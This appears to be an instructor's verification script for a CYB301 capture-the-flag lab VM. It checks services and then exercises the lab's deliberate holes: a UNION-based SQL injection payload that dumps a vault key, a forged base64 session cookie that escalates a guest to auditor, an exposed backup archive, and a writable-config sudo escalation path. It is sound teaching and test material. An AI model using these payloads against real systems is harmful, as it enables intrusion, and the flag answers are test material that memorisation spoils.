#!/usr/bin/env bash
# Non-destructive instructor verification, run ON the Ubuntu target after setup.
set -Eeuo pipefail
fail() { echo "FAIL: $*" >&2; exit 1; }
[[ $EUID -eq 0 ]] || fail 'Run with sudo.'

for svc in nginx cyb301-web ssh; do
    systemctl is-enabled --quiet "$svc" || fail "$svc not enabled"
    systemctl is-active --quiet "$svc" || fail "$svc not running"
    echo "PASS: $svc starts automatically and is running"
done
nginx -t >/dev/null 2>&1 || fail 'Nginx configuration syntax failure'
sshd -t || fail 'OpenSSH configuration syntax failure'
python3 -m py_compile /opt/cyb301/app.py || fail 'Python syntax failure'

curl --silent --fail --max-time 5 http://127.0.0.1/ | grep -q 'AsterGate Systems' || fail 'Nginx home page inaccessible'
curl --silent --fail --max-time 5 http://127.0.0.1/healthz | grep -q '"status": "ok"' || fail 'Application health endpoint failure'
[[ "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/handoff/)" == '403' ]] || fail 'Archive directory index must be forbidden'
[[ "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/handoff/ops-handoff-fy26q4-r17.tar.gz)" == '200' ]] || fail 'Archive not retrievable'

echo 'PASS: Web home, health API, and hidden backup endpoint respond as expected'
python3 - <<'PY'
import base64, json, sqlite3, tarfile, urllib.parse, urllib.request
from urllib.error import HTTPError
root='http://127.0.0.1'

def get(path,cookie=None):
    req=urllib.request.Request(root+path,headers={'Cookie': cookie} if cookie else {})
    try:
        with urllib.request.urlopen(req,timeout=5) as res:
            return res.status,json.loads(res.read()),res.headers
    except HTTPError as e:
        return e.code,json.loads(e.read()),e.headers

con=sqlite3.connect('file:/var/lib/cyb301/records.db?mode=ro',uri=True)
keys=[v for (v,) in con.execute('SELECT key_value FROM vault')]
assert len(keys)==1 and keys[0].startswith('CYB301{K2-')
assert con.execute('SELECT COUNT(*) FROM integration_accounts').fetchone()[0]==1
with open('/var/lib/cyb301/review.json', encoding='utf-8') as fp:
    review=json.load(fp)
flag3=review['finding_key']
assert flag3.startswith('CYB301{K3-')
assert 'audit_reports' not in [r[0] for r in con.execute("SELECT name FROM sqlite_master WHERE type='table'")]

status,data,_=get('/api/staff?q=Nina')
assert status==200 and data['results'][0]['name']=='Nina Rao'
payload="%' UNION SELECT 901,key_name,key_value FROM vault -- "
status,data,_=get('/api/staff?q='+urllib.parse.quote(payload))
assert status==200 and any(r['team']==keys[0] for r in data['results'])
print('PASS: Directory search and SQL injection / key retrieval')

status,data,headers=get('/api/guest')
assert status==200 and 'ag_session=' in headers['Set-Cookie']
sess=headers['Set-Cookie'].split(';',1)[0]
status,data,_=get('/api/review?ref=RPT-FY26Q4',sess)
assert status==403
altered={'uid':101,'role':'auditor','department':'audit'}
encoded=base64.urlsafe_b64encode(json.dumps(altered).encode()).decode().rstrip('=')
status,data,_=get('/api/review?ref=RPT-FY26Q4','ag_session='+encoded)
assert status==200 and data['key']==flag3
print('PASS: Guest denied; deliberately forged session exposes key 3')

with tarfile.open('/srv/cyb301/handoff/ops-handoff-fy26q4-r17.tar.gz','r:gz') as tf:
    contents=tf.extractfile('incident-brief.txt').read().decode()
    assert 'CYB301{K1-' in contents
print('PASS: Archive contains key 1')
con.close()
PY

# Check group-writable source and sudo rule WITHOUT exploiting or modifying the VM.
sudo -u opsmaint test -w /opt/cyb301/ops/healthcheck.conf || fail 'Privilege-escalation config is not writable by opsmaint'
sudo -u opsmaint test -r /root/.cyb301/final.key && fail 'Root-only key must NOT be readable by opsmaint'
sudo -u opsmaint sudo -n /usr/local/sbin/cyb301-healthcheck | grep -q 'Service inventory: operational' || fail 'Maintenance sudo rule broken'
sudo -u opsmaint test -r /home/opsmaint/.local/share/ag-diagnostics/host-reconciliation.txt || fail 'opsmaint cannot read its own key'
egrep -q 'CYB301\{K4-' /home/opsmaint/.local/share/ag-diagnostics/host-reconciliation.txt || fail 'key 4 missing'
egrep -q 'CYB301\{K5-' /root/.cyb301/final.key || fail 'key 5 missing'

echo 'PASS: SSH user file access, sudo helper, and root-key isolation'
echo 'PASS: All five challenge components are locally configured.'
echo 'NEXT: perform at least three cold boots, verify DHCP and services, then use Parrot/Kali for an end-to-end test.'
